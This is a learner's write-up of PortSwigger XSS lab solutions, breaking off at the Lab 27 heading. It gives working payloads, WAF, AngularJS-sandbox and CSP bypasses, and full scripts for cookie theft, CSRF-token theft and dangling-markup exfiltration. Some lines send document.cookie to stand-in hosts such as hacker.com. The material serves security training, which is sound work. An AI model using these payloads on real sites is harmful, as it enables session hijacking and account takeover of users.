# Cross-Site Scripting (XSS)

## 🧪 Lab 1: Reflected XSS into HTML context with nothing encoded

**Concept:** 
Reflected XSS occurs when an application receives data in an HTTP request and includes that data within the immediate response in an unsafe way. In this lab, the search function reflects the user's input directly into the HTML response without any sanitization or encoding.

**Methodology:**
1.  Located the search functionality on the website.
2.  Tested with a normal string (e.g., "hello") to see where it reflects in the response.
3.  Injected a basic JavaScript payload to test for execution.

**Payload Used:**
```html
<script>alert(1)</script>

Alternative Payloads (For Testing):

· <script>alert(document.cookie)</script> (To steal session cookies)
· <script>alert("Hacked by Tamanna")</script> (To display custom text)

Result:
The server reflected the payload without encoding it. The browser executed the JavaScript and displayed an alert box, successfully solving the lab.

Key Takeaway:

· Always test if input is reflected in the response.
· The <script> tag is used to define client-side JavaScript. When reflected unsafely, the browser executes it as code rather than displaying it as text.


# Cross-Site Scripting (XSS)

## 🧪 Lab 2: Stored XSS into HTML context with nothing encoded

**Concept:** 
Stored XSS (also known as Persistent XSS) occurs when an application receives data from an untrusted source and includes that data within its later HTTP responses in an unsafe way. The malicious script is stored in the website's database (e.g., in a comment section) and executed every time a user visits the page.

**Methodology:**
1.  Navigated to the comment section of the blog.
2.  Submitted a test comment with the payload in the comment field.
3.  The server stored the payload in the database without sanitization.

**Payload Used:**
```html
<script>alert(1)</script>

Result:

· The lab was marked as Solved immediately after submission.
· Refreshing the page or returning to the blog post triggered the alert box, proving the payload was stored and executed.

Real-World Impact (Why it's dangerous):

· Unlike Reflected XSS, a victim doesn't need to click a malicious link. They just need to visit the infected page.
· Attackers often use fetch() or XMLHttpRequest to silently steal document.cookie (Session Hijacking) in the background.
· Attackers can bypass basic filters using obfuscation (e.g., Base64 encoding) or obfuscating keywords.

# Cross-Site Scripting (XSS)

## 🧪 Lab 3: DOM XSS in document.write sink using source location.search

**Concept:** 
DOM-based XSS occurs when the vulnerability exists entirely in the client-side code (JavaScript) rather than the server-side. In this lab, the website uses the JavaScript function `document.write` to write data from the URL (`location.search`) directly into the HTML page without sanitization.

**Methodology:**
1.  Entered a test string in the search box and observed it was reflected in the URL and on the page.
2.  Analyzed the page source to understand how the input was being handled. Found that the input was being written inside an HTML attribute (likely inside an `<img>` tag).
3.  Crafted a payload to break out of the existing HTML context and inject a new tag.

**Payload Used:**
```html
"><svg onload=alert(1)>

Explanation:

· The "> part closes the existing HTML tag/attribute and breaks out of the context.
· <svg onload=alert(1)> is used because SVG tags execute the onload event handler immediately when the image loads. Other payloads like <img src=x onerror=alert(1)> also work here.

Result:
The payload was executed by the browser, displaying the alert box and solving the lab.

Key Takeaway:

· DOM XSS is dangerous because the server never sees the payload; the attack is executed entirely within the victim's browser.
· Sinks like document.write, innerHTML, and eval are common places to look for DOM XSS.


## 🧪 Lab 4: DOM XSS in innerHTML sink using source location.search

**Concept:** 
The browser's `innerHTML` property is used to insert data into a web page. Unlike `document.write`, inserting a `<script>` tag using `innerHTML` will not execute the JavaScript. However, DOM XSS is still possible by using other HTML tags that execute code via event handlers (like `onerror` or `onload`).

**Methodology:**
1.  Tested the search functionality and observed input reflected in the URL and rendered on the page.
2.  Attempted `<script>alert(1)</script>` but it did not execute (blocked by `innerHTML` behavior).
3.  Crafted a payload using an image tag with an error event handler.

**Payload Used:**
```html
<img src=x onerror=alert(1)>

Explanation:

· src=x forces the browser to attempt loading a non-existent image.
· This triggers an onerror event. The browser then executes the JavaScript inside onerror, bypassing the <script> restriction.

Key Takeaway:

· Context matters. If <script> is blocked or doesn't work (due to innerHTML), use alternative HTML tags like <svg onload=...> or <img src=x onerror=...> to execute JavaScript.


## 🧪 Lab 5: DOM XSS in jQuery anchor href attribute sink using location.search source

**Concept:** 
The application uses jQuery to read the URL parameter (`returnPath`) and inserts it directly into the `href` attribute of an anchor (`<a>`) tag. Because the `href` attribute accepts the `javascript:` pseudo-protocol, we can inject JavaScript code that executes when the link is clicked.

**Methodology:**
1.  Found the "Submit feedback" page and observed the `returnPath` parameter in the URL.
2.  Analyzed how the "Back" link was generated and found it was using the `returnPath` value.
3.  Crafted a payload using the `javascript:` protocol since `<script>` and `<img>` tags won't execute inside an `href` attribute.

**Payload Used:**
```text
javascript:alert(1)

Result:

· The payload was inserted into the link: <a href="javascript:alert(1)">Back</a>.
· Clicking the "Back" link executed the JavaScript and displayed the alert, solving the lab.

Real-World Impact:

· Attackers can use payloads like javascript:fetch('https://hacker.com?c='+document.cookie) to steal session cookies when a user clicks the link.


## 🧪 Lab 6: DOM XSS in jQuery selector sink using a hashchange event

**Concept:** 
The application uses the `location.hash` property as a jQuery selector to auto-scroll to a post. When the URL hash changes (`hashchange` event), the JavaScript executes. Because the input is not sanitized, we can inject a payload that triggers the `print()` function.

**Why direct payload failed:** 
Directly injecting the payload into the URL hash didn't trigger the `hashchange` event correctly in the victim's browser (or the payload was not rendered). 

**Exploitation (Using iframe):**
We used the Exploit Server to host a malicious `<iframe>` that forces the `hashchange` event.

**Payload Used (in Exploit Server Body):**
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/#" onload="this.src+='<img src=x onerror=print()>'"></iframe>


Explanation:

1. The <iframe> loads the lab page with an empty hash (#).
2. The onload event appends the <img src=x onerror=print()> payload to the iframe's src attribute.
3. This change in the URL hash triggers the hashchange event.
4. The insecure jQuery selector processes the new hash, attempts to load the image, fails, and executes the print() function via onerror.

Result:
The lab was solved successfully after delivering the exploit to the victim.


## 🧪 Lab 7: Reflected XSS into attribute with angle brackets HTML-encoded

**Concept:** 
The application reflects user input inside an HTML attribute (e.g., `<input value="...">`). The application HTML-encodes angle brackets (`<` and `>`) to prevent tag injection, but fails to encode double quotes (`"`). This allows an attacker to break out of the attribute and inject event handlers.

**Methodology:**
1.  Submitted a test string in the search box and observed it was reflected inside the `value` attribute of an `<input>` tag.
2.  Confirmed that `<script>` and `<img>` tags were blocked (HTML-encoded).
3.  Crafted a payload to break out of the attribute using a double quote and added an event handler.

**Payload Used:**
```html
" autofocus onfocus="alert(1)

Explanation:

· The first " closes the value attribute.
· autofocus automatically focuses the input field when the page loads.
· onfocus="alert(1)" executes the JavaScript as soon as the input field receives focus.

Result:
The payload executed successfully, displaying the alert box and solving the lab.

## 🧪 Lab 8: Stored XSS into anchor href attribute with double quotes HTML-encoded

**Concept:** 
The application stores user input (e.g., in the comment section) and reflects it inside the `href` attribute of an anchor (`<a>`) tag. While double quotes are HTML-encoded (preventing attribute breakout), the `href` attribute allows the `javascript:` pseudo-protocol. This means we can inject JavaScript directly into the link.

**Methodology:**
1.  Navigated to the comment section and submitted a test comment.
2.  Noticed the "Website" input field is reflected as a link (`<a href="...">`) next to the commenter's name.
3.  Attempted to break out using `"><script>`, but double quotes were HTML-encoded.
4.  Used the `javascript:` protocol in the Website field.

**Payload Used (in the Website field):**
```text
javascript:alert(1)

Result:

· The payload was stored in the database.
· When the comment was viewed, clicking the user's name executed the JavaScript payload, solving the lab.

Real-World Impact:

· Attackers can use javascript:fetch('https://hacker.com?c='+document.cookie) to steal session cookies. Because this is Stored XSS, any user who clicks the infected link will be compromised.

Key Takeaway:

· Always validate and sanitize URL inputs. Don't allow dangerous protocols like javascript: in href attributes.


## 🧪 Lab 9: Reflected XSS into a JavaScript string with angle brackets HTML encoded

**Concept:** 
The application reflects user input inside a JavaScript string variable (e.g., `var searchTerm = 'YOUR_INPUT';`). Angle brackets (`<` and `>`) are HTML-encoded, preventing tag injection. However, single quotes (`'`) are not encoded, allowing us to break out of the string and execute JavaScript directly.

**Methodology:**
1.  Entered a test string in the search box and viewed the page source.
2.  Found the input reflected inside a `<script>` tag: `var searchTerm = 'test';`.
3.  Crafted a payload to close the string and inject a JavaScript expression.

**Payload Used:**
```javascript
'-alert(1)-'

Explanation:

· The first ' closes the string assigned to searchTerm.
· - acts as a minus operator, allowing alert(1) to be evaluated as an expression.
· The final -' prevents syntax errors by handling the remaining code.

Result:
The payload executed successfully, displaying the alert box and solving the lab.

Key Takeaway:

· When injecting into a JavaScript context, focus on breaking out of the string using quotes (' or "). Payloads like '-alert(1)-' or ';alert(1)// are extremely common in this scenario.

## 🧪 Lab 10: DOM XSS in document.write sink using source location.search inside a select element

**Concept:** 
The application uses the `location.search` (e.g., `storeId` parameter) and `document.write` to insert data into a `<select>` element as an `<option>`. Because the input is not sanitized, we can break out of the `<select>` element and inject a malicious HTML tag.

**Methodology:**
1.  Found the `storeId` parameter in the URL and observed it reflected inside a `<select>` dropdown menu.
2.  Attempted to inject `<img>` directly, but it was trapped inside the `<option>` tag.
3.  Crafted a payload to close the `value` attribute, close the `<option>`, close the `<select>`, and then inject the malicious tag.

**Payload Used:**
```html
">< /select><img src=1 onerror=alert(1)>

(Note: In the URL, spaces were encoded as %20)

Explanation:

· "> breaks out of the value attribute and the <option> tag.
· </select> closes the dropdown menu.
· <img src=1 onerror=alert(1)> executes the JavaScript when the image fails to load.

Real-World Impact:

· Attackers can hijack user sessions by injecting fetch() payloads, or perform phishing attacks by injecting fake forms directly into the webpage's UI components like dropdowns.

Key Takeaway:

· When injecting into a specific HTML context (like a <select> or a table), always check the surrounding tags. You may need to close them properly (">, </tag>) before your payload can execute.

## 🧪 Lab 11: DOM XSS in AngularJS expression with angle brackets and double quotes HTML-encoded

**Concept:** 
The application uses the AngularJS framework. When AngularJS detects expressions enclosed in double curly braces (`{{ }}`), it evaluates them. Because angle brackets and double quotes are HTML-encoded, traditional XSS payloads (`<script>`) won't work. Instead, we use AngularJS expressions to execute JavaScript, bypassing its sandbox protection.

**Methodology:**
1.  Noticed the page uses AngularJS (via the `ng-app` directive in the source code).
2.  Tested with `{{1+2}}` and confirmed it returned `3`, proving the expression was evaluated.
3.  Crafted a payload to escape the AngularJS sandbox and execute `alert(1)`.

**Payload Used:**
```text
{{$on.constructor('alert(1)')()}}

(Alternative payload: {{constructor.constructor('alert(1)')()}})

Explanation:

· $on is an AngularJS object. By accessing its constructor, we reach the base JavaScript Function constructor.
· We pass 'alert(1)' as a string to the Function constructor, which compiles it into a function, and the final () executes it, bypassing the sandbox.

Real-World Impact:

· AngularJS sandbox escapes allow attackers to execute arbitrary JavaScript in the victim's browser, leading to session hijacking and phishing.

Key Takeaway:

· When angle brackets are blocked, look for other execution contexts, such as template engines (AngularJS, Vue.js) or JavaScript string literals.

## 🧪 Lab 12: Reflected DOM XSS

**Concept:** 
The application uses an AJAX request to fetch search results from the server. The server returns the data in JSON format. The client-side JavaScript then processes this JSON. However, because the application uses an insecure function (like `eval()`) to parse the JSON, we can inject a payload that breaks out of the JSON string and executes JavaScript.

**Methodology:**
1.  Searched for a test string and monitored the Network tab in Developer Tools.
2.  Observed the server returning a JSON response: `{"searchTerm":"test"}`.
3.  Crafted a payload to escape the JSON string and execute code.

**Payload Used:**
```javascript
\"-alert(1)}//

Explanation:

· \" escapes the double quote inside the JSON string, breaking out of it.
· -alert(1) is evaluated as a JavaScript expression.
· } // closes the JSON object and comments out the rest of the original code to prevent syntax errors.

Real-World Impact:

· This vulnerability is common in AJAX-heavy applications. Attackers can hijack sessions or perform phishing attacks by injecting scripts that execute when the user interacts with the search feature.

Key Takeaway:

· When dealing with JSON data, always look for how it is parsed on the client side. Avoid using eval() for parsing; use JSON.parse() instead.


## 🧪 Lab 13: Stored DOM XSS

**Concept:** 
This lab demonstrates a stored DOM vulnerability in the blog comment functionality. The website attempts to prevent XSS by using the JavaScript `replace()` function to HTML-encode angle brackets (`<` and `>`). However, the `replace()` function only replaces the first occurrence of the string. 

**Methodology:**
1. Submitted a comment to see how it was stored and rendered.
2. Attempted to inject `<img src=1 onerror=alert(1)>` directly, but it was HTML-encoded.
3. Realized the website was using a flawed `replace()` function.

**Payload Used:**
```html
<><img src=1 onerror=alert(1)>

Explanation:

· The first <> pair is replaced by the flawed replace() function.
· The subsequent <img> tag is ignored by the filter and executed by the browser.
· The image fails to load, triggering the onerror event and executing the JavaScript.

Result:
The lab was solved. This highlights that client-side sanitization using replace() for only the first occurrence is highly vulnerable.

Key Takeaway:

· Never use simple replace() functions for sanitization. Use robust libraries like DOMPurify or ensure all occurrences are encoded.


## 🧪 Lab 14: Reflected XSS into HTML context with most tags and attributes blocked

**Concept:** 
The application uses a Web Application Firewall (WAF) that blocks most common HTML tags and event attributes. However, the blacklist is incomplete. We need to find a tag and an attribute that are not blocked and can trigger JavaScript automatically.

**Methodology:**
1.  Tested standard payloads (`<img>`, `<script>`) and confirmed they were blocked.
2.  Used Burp Intruder to brute-force a list of HTML tags. Found that `<body>` returned a 200 OK response.
3.  Used Burp Intruder to brute-force event attributes. Found that `onresize` returned a 200 OK response.
4.  Since `onresize` requires window resizing (which the victim bot doesn't do), we used the Exploit Server to force it.

**Payload Used (in Exploit Server Body):**
```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/?search=%22%3E%3Cbody%20onresize=print()%3E" onload=this.style.width='100px'>

Explanation:

· The URL payload "><body onresize=print()> breaks out of the search context and injects the body tag.
· The onload event of the iframe changes its width, which forces the browser to trigger the onresize event inside the iframe, executing print() without user interaction.

Real-World Impact:

· WAFs are often bypassed by finding edge-case tags (like <body>, <details>, <marquee>) or less common event handlers (like onbeforeinput, onanimationstart). Attackers can trigger these automatically without the victim clicking anything.

## 🧪 Lab 15: Reflected XSS into HTML context with all tags blocked except custom ones

**Concept:** 
The application blocks all standard HTML tags using a blacklist. However, it fails to block custom HTML tags (tags with names that aren't standard HTML, like `<xss>`). We can use a custom tag with a focus event (`onfocus`) and the `tabindex` attribute to automatically execute JavaScript without user interaction.

**Methodology:**
1.  Tested standard tags and confirmed they were blocked.
2.  Crafted a payload using a custom `<xss>` tag with an auto-focus trigger.
3.  Since the victim bot won't click anything, we used the Exploit Server with an `<iframe>` to load the payload automatically.

**Payload Used (in the search box):**
```html
<xss id=x tabindex=1 onfocus=alert(document.cookie)>

Payload Used (in Exploit Server Body):
<script>
    location = 'https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cxss+id%3Dx+onfocus%3Dalert%28document.cookie%29%2Btabindex%3D1%3E';
</script>

Explanation:

· tabindex=1 forces the browser to focus on the custom tag when the page loads.
· onfocus then triggers the JavaScript automatically.
· The Exploit Server redirects the victim's browser to the vulnerable URL, triggering the XSS without any user interaction.

Real-World Impact:

· Blacklist filters are easily bypassed by using custom HTML tags or lesser-known tags. Attackers can trigger these events automatically, leading to session hijacking or data theft.

## 🧪 Lab 16: Reflected XSS with some SVG markup allowed

**Concept:** 
The application uses a blacklist to block standard HTML tags and event handlers. However, it fails to block certain SVG tags (like `<svg>` and `<animatetransform>`) and their associated event handlers (like `onbegin`). Because `onbegin` triggers automatically when an animation starts, it allows us to execute JavaScript without user interaction.

**Methodology:**
1.  Tested standard payloads and observed they were blocked.
2.  Used Burp Intruder to brute-force HTML tags. Found that `<svg>`, `<animatetransform>`, `<image>`, and `<title>` returned a 200 OK response.
3.  Used Burp Intruder again to test event attributes within `<svg><animatetransform>`. Found that `onbegin` returned a 200 OK response.
4.  Combined the allowed tag and attribute to create the final payload.

**Payload Used:**
```html
<svg><animatetransform onbegin=alert(1)>

Explanation:

· The custom SVG tags bypass the blacklist.
· The onbegin event fires automatically when the browser attempts to start the animation, executing the payload without user interaction.

Real-World Impact:

· WAF blacklists are often bypassed by using less common HTML/SVG tags. Automated event handlers like onbegin make it possible to execute zero-click XSS attacks, leading to immediate session hijacking.

## 🧪 Lab 17: Reflected XSS in canonical link tag

**Concept:** 
The application reflects user input inside the `href` attribute of a `<link rel="canonical">` tag within the `<head>` section. Because tags like `<script>` or `<img>` do not render in the `<head>`, we must break out of the attribute and use the `accesskey` attribute to trigger an event (like `onclick`) via a keyboard shortcut.

**Methodology:**
1.  Observed the reflected input inside the canonical link tag's `href` attribute.
2.  Attempted standard payloads, but they didn't work inside the `<head>`.
3.  Crafted a payload to break out of the `href` attribute and inject `accesskey` and `onclick`.

**Payload Used:**
```html
'accesskey='X' onclick='alert(1)

Explanation:

· The single quote ' breaks out of the href attribute.
· accesskey='X' allows the user to trigger the link using a keyboard shortcut (Alt+X).
· onclick='alert(1)' executes the payload when the shortcut is pressed.

Real-World Impact:

· Attackers can abuse accesskey to trick users into executing malicious scripts via keyboard shortcuts. It can also be used for SEO poisoning by altering the canonical link.

## 🧪 Lab 18: Reflected XSS into a JavaScript string with single quote and backslash escaped

**Concept:** 
The application reflects user input inside a JavaScript string (`var searchTerm = 'YOUR_INPUT';`). It attempts to prevent XSS by escaping both single quotes (`'`) and backslashes (`\`). Because we cannot break out of the string using quotes, we must break out of the surrounding `<script>` tag instead.

**Methodology:**
1.  Tested standard payloads and confirmed that quotes and backslashes were being escaped.
2.  Tried injecting `<img>` and `<svg>` but they were blocked by a filter.
3.  Realized that since we are inside a `<script>` block, we can close the block manually.

**Payload Used:**
```html
</script><script>alert(1)</script>

Explanation:

· The first </script> closes the existing script tag.
· The subsequent <script>alert(1)</script> creates a new script block, executing the payload.

Real-World Impact:

· Escaping quotes and backslashes is not enough if the surrounding HTML tags are not properly sanitized. Attackers can break out of the script tag to execute code.

## 🧪 Lab 19: Reflected XSS into a template literal with angle brackets, single, double quotes, backslash and backticks Unicode-escaped

**Concept:** 
The application reflects user input inside a JavaScript template literal (e.g., `var searchTerm = \`YOUR_INPUT\`;`). It blocks or escapes almost all special characters including `<`, `>`, `'`, `"`, `\`, and backticks (`` ` ``). However, it fails to block the `${}` syntax, which allows JavaScript evaluation within template literals.

**Methodology:**
1.  Tested standard breakout payloads and confirmed they were blocked.
2.  Recognized the context as a template literal.
3.  Used the `${...}` interpolation syntax to execute code without needing to break out of the string.

**Payload Used:**
```javascript
${alert(1)}
Explanation:

· The ${} syntax in JavaScript template literals evaluates the expression inside it.
· Since the payload doesn't use any blocked characters, it bypasses the filter and executes alert(1) when the browser processes the template string.

Real-World Impact:

· Modern web applications heavily use template literals. Attackers can exploit this by injecting expressions like ${fetch('https://attacker.com/?c='+document.cookie)} to steal user sessions without using traditional HTML tags.

## 🧪 Lab 20: Exploiting cross-site scripting to steal cookies

**Concept:** 
Stored XSS vulnerability in the blog comment section. A simulated victim views all comments. Since Burp Collaborator is unavailable in Community Edition and external interactions are blocked, we use a CSRF-like fetch request from the victim's browser to post their `document.cookie` as a new comment on the site itself.

**Methodology:**
1. Identified Stored XSS in the comment field (no sanitization).
2. Crafted a JavaScript payload that grabs the CSRF token, submits a form via `fetch('/post/comment')` with `document.cookie` as the comment body.
3. Posted the payload (using `postId=4`).
4. Waited for the victim bot to view the comment and execute the script.
5. Refreshed the page and retrieved the victim's session cookie from the `victim_cookie` comment.
6. Replaced our own `session` cookie in Burp Repeater/DevTools with the victim's cookie and accessed `/my-account`.
7. Logged in as `administrator` (Session Hijacking).

**Payload Used:**
```html
<script>
window.addEventListener('DOMContentLoaded', function() {
    var token = document.getElementsByName('csrf')[0].value;
    var data = new FormData();
    data.append('csrf', token);
    data.append('postId', 4);
    data.append('comment', document.cookie);
    data.append('name', 'victim_cookie');
    data.append('email', 'victim@test.com');
    data.append('website', 'http://test.com');
    fetch('/post/comment', {
        method: 'POST',
        mode: 'no-cors',
        body: data
    });
});
</script>

Real-World Impact:

· Session Hijacking: Stealing a session cookie allows an attacker to impersonate the victim without knowing their credentials, leading to complete Account Takeover (ATO).
· Mitigation: Always set HttpOnly on session cookies to block JavaScript access, and enforce SameSite attributes.


## 🧪 Lab 21: Exploiting XSS to bypass CSRF defenses

**Concept:** 
The application has a Stored XSS vulnerability in blog comments and a CSRF-protected email change endpoint (`/my-account/change-email`). Normally, CSRF tokens prevent cross-origin attacks because attackers cannot read responses due to Same-Origin Policy. However, because XSS executes in the same origin, the malicious script can fetch the `/my-account` page, extract the valid `csrf` token, and submit a forged state-changing request.

**Methodology:**
1. Confirmed Stored XSS in the comment field.
2. Crafted a JavaScript payload that makes an XHR GET request to `/my-account`.
3. Parsed the HTML response with regex to extract the CSRF token (`name="csrf" value="..."`).
4. Sent a POST request to `/my-account/change-email` with the stolen token and an attacker-controlled email.
5. Delivered the payload via comment; the victim bot executed it and the email was changed, solving the lab.

**Payload Used:**
```html
<script>
var req = new XMLHttpRequest();
req.onload = handleResponse;
req.open('get', '/my-account', true);
req.send();
function handleResponse() {
    var token = this.responseText.match(/name="csrf" value="(\w+)"/)[1];
    var changeReq = new XMLHttpRequest();
    changeReq.open('post', '/my-account/change-email', true);
    changeReq.send('csrf=' + token + '&email=test@test.com');
};
</script>

Why CSRF fails against XSS:

· CSRF tokens assume the attacker cannot read same-origin responses. XSS runs inside the origin, breaking that assumption.
· The browser automatically attaches the victim's session cookie to the XHR request.

Real-World Impact:

· Account Takeover: Changing the victim's email allows the attacker to trigger password reset and take full control of the account.
· CSRF Bypass in Bug Bounty: Chaining XSS with CSRF turns a medium/low issue into a Critical (P1) exploit.
· Mitigation: Fix the XSS (output encoding, CSP), use SameSite cookies, and require password confirmation for sensitive actions.


## 🧪 Lab 22: Reflected XSS with AngularJS sandbox escape without strings (Expert Level)

Concept: 
The application uses AngularJS (legacy 1.x) and reflects user input inside an AngularJS expression context. To solve the lab, we must escape the AngularJS sandbox and execute alert():

    The $eval function is unavailable.
    We cannot use any string literals (single/double quotes) in AngularJS expressions.



Methodology:

    Identified that AngularJS expressions are evaluated from the search parameter.
    Since quotes (' or ") are blocked/unavailable, string creation must rely on JavaScript constructors and methods like toString().constructor.
    AngularJS's sandbox uses the charAt() method to inspect characters and filter dangerous tokens.
    Overwrote String.prototype.charAt with [].join to break the sandbox character-checking mechanism.
    Used String.fromCharCode() with ASCII codes to build the payload string without quotes.
    Leveraged AngularJS's orderBy filter to evaluate the constructed expression.



Payload Used (URL-encoded):
```text
/?search=1&toString().constructor.prototype.charAt%3d[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
You sent
Decoded Payload:
/search=1&toString().constructor.prototype.charAt=[].join;[1]|orderBy:toString().constructor.fromCharCode(120,61,97,108,101,114,116,40,49,41)=1
You sent
ASCII Breakdown for fromCharCode:

· 120 = x
· 61 = =
· 97, 108, 101, 114, 116 = alert
· 40 = (
· 49 = 1
· 41 = )
· Resulting string: x=alert(1)

Explanation:

· toString().constructor.prototype.charAt=[].join overwrites charAt() so AngularJS's sandbox fails to inspect characters properly.
· toString().constructor.fromCharCode(...) constructs x=alert(1) without using any quote characters.
· [1]|orderBy:... forces AngularJS's orderBy filter to evaluate the payload.
· Leading 1& and trailing =1 make the overall expression syntactically valid.

Real-World Impact:

· Legacy AngularJS 1.x applications (still found in enterprise admin panels and banks) are vulnerable to sandbox bypasses even when quotes and $eval are blocked.
· Attackers can execute arbitrary JavaScript in the victim's browser, steal document.cookie, hijack sessions, or perform CSRF-less state-changing actions.

Key Takeaway:

· Blacklisting quotes (', ") does not prevent code execution; fromCharCode() and constructor chains can bypass string restrictions.
· Client-side sandboxes are not a security boundary. Migrating away from legacy AngularJS is mandatory.


## 🧪 Lab 23: Reflected XSS with AngularJS sandbox escape and CSP (Expert Level)

Concept: 
The application uses AngularJS and enforces a strict Content Security Policy (CSP) that blocks inline <script> tags. To execute JavaScript and alert document.cookie, we must bypass both CSP and the AngularJS sandbox without user interaction.

Methodology:

    Identified AngularJS directives are evaluated in the reflected search parameter.
    Used an <input> element with the ng-focus directive to bypass CSP (no <script> tag required).
    Appended #x to the URL to auto-focus the input element on load, triggering ng-focus without user interaction.
    Used $event.composedPath() (or .path) to obtain an array ending with the window object, escaping sandbox restrictions.
    Passed the expression into AngularJS's orderBy filter to force evaluation.
    Used (z=alert)(document.cookie) assignment trick to call alert.



Payload Used (in Exploit Server Body):
```html
<script>
location='https://YOUR-LAB-ID.web-security-academy.net/?search=%3Cinput%20id=x%20ng-focus=$event.composedPath()|orderBy:%27(z=alert)(document.cookie)%27%3E#x';
</script>
You sent
Decoded Reflected Payload:
<input id=x ng-focus=$event.composedPath()|orderBy:'(z=alert)(document.cookie)'>#x
You sent
Explanation:

· CSP Bypass: ng-focus is an AngularJS directive, not an inline script tag, so CSP allows it.
· Auto Trigger: #x in the URL forces browser focus onto id="x".
· Sandbox Escape: $event.composedPath() leaks the window object reference.
· Filter Execution: orderBy evaluates the expression (z=alert)(document.cookie), executing alert(document.cookie).

Real-World Impact:

· Legacy AngularJS apps can be exploited even under strict CSP.
· Allows zero-click session cookie theft, leading to Account Takeover (ATO).
· Demonstrates that client-side sandboxes and CSP are not sufficient if the underlying framework is outdated or user input is insecurely reflected.

Mitigation:

· Migrate away from legacy AngularJS (1.x).
· Use a strict CSP with nonces/hashes and avoid unsafe-eval/unsafe-inline.
· Properly encode and sanitize reflected user inputs.


## 🧪 Lab 24: Reflected XSS with event handlers and href attributes blocked (Expert Level)

Concept: 
The application reflects user input into the HTML context. A Web Application Firewall (WAF) blocks all common event handlers (e.g., onerror, onload, onclick) and the href attribute. To solve the lab, we must find an allowed tag/attribute combination that can execute JavaScript without using blocked syntax.

Methodology:

    Tested standard payloads (<script>, <img onerror>) and event handlers; all were blocked.
    Identified that SVG-related tags (<svg>, <a>, <animate>, <text>) are not blocked.
    Used SVG's <animate> element to dynamically set the href attribute on the parent <a> tag at runtime, bypassing the WAF's static blocking of href.
    Added <text> to display clickable text for user interaction.



Payload Used:
```html
<svg><a><animate attributeName=href values=javascript:alert(1) /><text x=20 y=20>Click me</text></a>
You sent
Explanation:

· <svg> switches the browser into the SVG namespace where animation tags are supported.
· <animate attributeName=href values=javascript:alert(1) /> dynamically sets the href attribute of the <a> tag to javascript:alert(1) at runtime, bypassing the WAF which blocks static href attributes.
· <text>Click me</text> renders clickable text that executes the JavaScript when clicked.

Real-World Impact:

· WAF blacklists are easily bypassed using less common SVG/MathML elements and dynamic attribute manipulation.
· Attackers can inject phishing links or execute javascript: payloads (e.g., stealing document.cookie) even when href is blocked.

Mitigation:

· Do not rely solely on blacklist-based WAFs.
· Apply context-aware HTML encoding to all reflected inputs.
· Enforce a strict Content Security Policy (CSP) that disallows javascript: URIs and inline execution.


## 🧪 Lab 25: Reflected XSS in a JavaScript URL with some characters blocked (Expert Level)

Concept: 
The application reflects user input inside a javascript: URL within an anchor tag's href attribute. Parentheses () and spaces are blocked. To solve the lab, we must break out of the existing JavaScript context and execute alert(1337) without using blocked characters.

Methodology:

    Identified the reflection point inside javascript:fetch('/analytics', {method:'post',body:'/post%3fpostId%3d...'}).finally(_ => window.location = '/').
    Since () and spaces are blocked, we used an arrow function to create a block for throw, replaced spaces with /**/ comments, and leveraged window.onerror to invoke alert.
    Forced string conversion of window (which calls toString) to trigger the function.



Payload Used (Decoded):
```javascript
'},x=x=>{throw/**/onerror=alert,1337},toString=x,window+'',{x:'
You sent
URL-Encoded Payload:
/post?postId=5&%27},x=x=%3E{throw/**/onerror=alert,1337},toString=x,window%2b%27%27,{x:%27
You sent
Explanation:

· '}, breaks out of the existing object/string context.
· x=x=>{throw/**/onerror=alert,1337} defines an arrow function that assigns alert to window.onerror and throws 1337.
· toString=x sets window.toString to this function.
· window+'' coerces window to a string, triggering toString(), which executes the function and invokes onerror → alert(1337).
· Clicking the "Back to blog" link triggers the javascript: URL.

Real-World Impact:

· Blacklist filters (blocking parentheses/spaces) are insufficient. JavaScript language quirks (arrow functions, throw, onerror, type coercion) can bypass restrictions.
· Demonstrates the importance of deep JavaScript knowledge in advanced XSS exploitation.

Mitigation:

· Never place user input directly into javascript: URLs.
· Use strict CSP that disallows javascript: URIs.
· Apply context-aware output encoding.


## 🧪 Lab 26: Reflected XSS protected by very strict CSP, with dangling markup attack (Practitioner Level)

Concept: 
The application has a very strict CSP blocking inline/external scripts, reflects input in the email query parameter on /my-account, and requires a CSRF token to change the email. To solve the lab, we use HTML injection (Form Hijacking / Dangling Markup) to leak the CSRF token to our Exploit Server, then use that token to change the victim's email to hacker@evil-user.net.

Why CSP didn't stop it: 
CSP only blocks JavaScript execution, not HTML injection or form submissions. By using formaction + formmethod="get", we hijacked the original form (which contains the CSRF token) to send the token to our server in the URL. The actual JS payload ran on the Exploit Server's origin, which is outside the lab's CSP.

Methodology:

    Logged in as wiener:peter and inspected the email change form; noticed a hidden csrf token and client-side type="email" validation.
    Found that ?email= on /my-account reflects unsanitized HTML (escaped quotes closed the input).
    Bypassed client-side validation using a valid email prefix (foo@example.com">...).
    Injected a <button formaction="https://EXPLOIT-SERVER/exploit" formmethod="get">Click me</button> to hijack the form and leak the CSRF token via GET query params when the victim clicks.
    Exploit Server script Stage 1 (no csrf param): Redirect victim to the injected /my-account?email=... URL.
    Victim bot clicks "Click me", sending csrf token to Exploit Server in URL.
    Exploit Server script Stage 2 (with csrf param): Dynamically create and submit a POST form to /my-account/change-email with csrf and email=hacker@evil-user.net.



Exploit Server Payload:
```html
<body>
<script>
const academyFrontend = "https://YOUR-LAB-ID.web-security-academy.net/";
const exploitServer = "https://YOUR-EXPLOIT-SERVER-ID.exploit-server.net/exploit";

const url = new URL(location);
const csrf = url.searchParams.get('csrf');

if (csrf) {
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');
    token.name = 'csrf';
    token.value = csrf;
    email.name = 'email';
    email.value = 'hacker@evil-user.net';
    form.method = 'post';
    form.action = academyFrontend + 'my-account/change-email';
    form.append(email);
    form.append(token);
    document.documentElement.append(form);
    form.submit();
} else {
    const payload = 'foo@example.com"></form><form class="login-form" name="change-email-form" action="' + exploitServer + '" method="GET"><button class="button" type="submit">Click me</button>';
    location = academyFrontend + 'my-account?email=' + encodeURIComponent(payload);
}
</script>
</body>
You sent
Key Takeaway:

· Strict CSP without form-action 'self' does not prevent form hijacking/dangling markup.
· Client-side email validation is not a security control.
· Always encode quotes (") and use form-action 'self' in CSP.


## 🧪 Lab 27: Reflected XSS protected by CSP, with CSP bypass (Expert Level)

